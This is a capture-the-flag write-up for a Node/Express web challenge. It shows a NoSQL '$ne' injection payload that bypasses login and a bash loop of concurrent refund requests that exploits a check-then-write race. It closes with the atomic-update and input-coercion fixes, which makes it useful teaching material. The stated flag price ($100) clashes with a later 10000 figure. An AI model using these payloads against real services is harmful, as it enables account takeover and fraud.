# The Mana Vault — web (500)

**Flag:** `FLAG{r4cE_c0Nd1710N_H74n_k41_perU51_en705_Ulh2?}`

> rare cards, honest prices, no take-backs *(except refunds)*

Live instance: `offers.zero-days.shop:PORT` (Node/Express).

## TL;DR

Login passes the raw JSON body into a MongoDB-style filter, so `{"$ne": null}` logs me in with no credentials. The flag costs far more than the starting balance, but the refund endpoint has a TOCTOU race: fired concurrently against one purchase, several refunds slip through before the "refunded" flag is written. Loop buy → mass-concurrent-refund until the balance clears the flag price.

## Recon

No registration. The site starts you with a $1 balance; the grand prize (the flag) costs $100. The login endpoint accepts a JSON body `{username, password}`.

## Step 1 — NoSQL auth bypass

The body is dropped straight into a Mongo filter, so an operator object works where a string was expected:

```bash
curl -X POST .../api/login \
  -H 'content-type: application/json' \
  -d '{"username":{"$ne":null},"password":{"$ne":null}}'
# {"ok":true,"username":"guildmaster"}
```

`$ne: null` matches "any user that exists," logging me in as the first account — no password needed.

## Step 2 — Refund race (TOCTOU)

Refunding the same `purchaseId` twice in sequence is rejected (`already refunded`). But the check and the write aren't atomic — firing many refunds **at once** lets several pass before the flag is persisted:

```bash
for i in $(seq 1 80); do
  curl -s -X POST .../api/refund \
    -H 'content-type: application/json' \
    -d "{\"purchaseId\":\"$pid\"}" &
done; wait
```

Each burst nets 2–3 successful refunds on a single purchase instead of 1.

## Step 3 — Grind to the flag price

Automate it: buy the most expensive item I can currently afford, fire ~80 concurrent refunds at that purchase, check the balance, repeat. The balance climbs each round and clears 10000 in a handful of rounds. Then:

```bash
curl -X POST .../api/buy-flag
# {"flag":"FLAG{r4cE_c0Nd1710N_H74n_k41_perU51_en705_Ulh2?}"}
```

(The item catalogue and ports are reshuffled on every redeploy; the bug is identical each time.)

## Flag

```
FLAG{r4cE_c0Nd1710N_H74n_k41_perU51_en705_Ulh2?}
```

## What I learned

- Unvalidated JSON into a Mongo query is auth bypass by `$ne`/`$gt`; inputs must be coerced to strings before they reach the filter.
- "Check then write" without a lock or atomic update is a race. The fix is an atomic `updateOne({_id, refunded:false}, {$set:{refunded:true}})` and acting only if it modified a document.
